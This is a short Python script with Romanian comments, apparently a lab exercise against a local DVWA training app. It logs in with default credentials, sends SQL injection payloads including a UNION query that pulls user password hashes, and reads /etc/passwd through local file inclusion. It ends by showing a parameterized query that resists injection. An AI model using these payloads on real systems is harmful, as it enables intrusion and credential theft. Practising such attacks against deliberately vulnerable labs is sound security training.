import re
import sqlite3
import requests

BAZA = "http://192.168.184.132/dvwa"
LOGIN = BAZA + "/login.php"
SQLI = BAZA + "/vulnerabilities/sqli/"
LFI = BAZA + "/vulnerabilities/fi/"

s = requests.Session()
pagina = s.get(LOGIN, timeout=5)
m = re.search(r"name='user_token' value='([^']+)'", pagina.text)
date_login = {"username": "admin", "password": "password", "Login": "Login"}
if m:
    date_login["user_token"] = m.group(1)
aut = s.post(LOGIN, data=date_login, timeout=5)
print("Autentificare:", aut.status_code)

def cere(url, **kw):
    return s.get(url, timeout=5, **kw)

# B1 - Cerere normala
url = SQLI
normal = cere(url, params={"id": "1", "Submit": "Submit"})
print(len(normal.text), "octeti")
print(normal.text)

# B2 - SQL Injection
payload = "1' OR '1'='1"
atac = cere(url, params={"id": payload, "Submit": "Submit"})
print("Raspuns atac:", len(atac.text), "octeti")
if len(atac.text) > len(normal.text):
    print("posibil SQLi")
else:
    print("Nu s-a observat o crestere a raspunsului")

# B3 - Mai multe payload-uri
payloads = ["1' OR '1'='1", "1' OR 1=1-- -", "1' AND '1'='2"]
for p in payloads:
    r = cere(url, params={"id": p, "Submit": "Submit"})
    print(p, len(r.text))

# B4 - LFI
p = "../../../../etc/passwd"
r = cere(LFI, params={"page": p})
if "root:" in r.text:
    print("LFI confirmat")
    print("\nPrimele linii:")
    print("\n".join(r.text.splitlines()[:10]))
else:
    print("LFI neconfirmat")

# B5 - UNION si cautarea hash-urilor
union = "1' UNION SELECT user,password FROM users-- -"
r = cere(url, params={"id": union, "Submit": "Submit"})
hashuri = re.findall(r"([a-f0-9]{32})", r.text)
print("hash-uri gasite:")
print(hashuri if hashuri else "Nu au fost gasite hash-uri.")

# B6 - Interogare parametrizata
con = sqlite3.connect(":memory:")
cur = con.cursor()
cur.execute("CREATE TABLE u (nume TEXT, parola TEXT)")
cur.execute("INSERT INTO u VALUES (?, ?)", ("admin", "secret"))
valoare = "' OR '1'='1"
cur.execute("SELECT * FROM u WHERE nume = ?", (valoare,))
print("Rezultat:")
print(cur.fetchall())
con.close()
